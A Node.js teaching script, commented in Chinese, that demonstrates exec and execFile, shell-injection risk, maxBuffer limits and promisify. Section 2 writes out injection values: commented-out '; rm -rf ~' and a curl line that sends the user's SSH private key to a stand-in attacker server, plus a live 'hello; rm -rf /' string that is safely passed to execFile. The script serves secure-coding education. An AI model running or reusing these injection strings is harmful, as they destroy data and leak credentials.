// exec / execFile：一次性命令 + ⚠️ shell 注入风险演示

const { exec, execFile } = require('node:child_process');

// === 1. exec：走 shell，可以用 shell 语法，方便但有坑 ===
exec('echo "当前目录: $(pwd)"; node -v', (err, stdout, stderr) => {
  console.log('1. exec + shell 语法:', stdout.trim());
});

// === 2. ⚠️ 注入风险：永远不要把用户输入拼进 exec 的命令字符串 ===
// 模拟恶意用户输入（注释掉的反例，别真解开在敏感目录跑）：
// const malicious = '; rm -rf ~';  // 或者 '; curl 攻击者服务器?token=$(cat ~/.ssh/id_rsa)'
// exec(`echo "${malicious}"`, ...)  // shell 会把第二段当新命令执行！

// 正确姿势 1：execFile，参数走数组，不走 shell
const userInput = 'hello; rm -rf /'; // 恶意输入
execFile('echo', [userInput], (err, stdout) => {
  console.log('2. execFile 把它当纯文本:', stdout.trim(), '← 没有被执行！');
});

// 正确姿势 2：实在要 shell，用 sh -c 参数化 + 严格白名单校验
// === 3. exec 默认 maxBuffer 为 1 MiB（可配置；spawn 以流方式读取，不会聚合成一个 stdout 字符串）===
exec('seq 1 3000000', { maxBuffer: 1024 * 1024 }, (err, stdout, stderr) => {
  if (err) {
    console.log('3. 超过 maxBuffer:', err.message.split('\n')[0], '← exec 会崩，spawn 不会');
  }
});

// === 4. promisify：现代写法 ===
const { promisify } = require('node:util');
const execAsync = promisify(execFile);

(async () => {
  const { stdout } = await execAsync('node', ['-v']);
  console.log('4. promisify + await 写法:', stdout.trim());
  console.log('\n→ 生产代码推荐：spawn（流式）或 execFile+promisify（一次性）');
  console.log('  涉及用户输入的拼接：一律 execFile 参数数组，零容忍');
})();
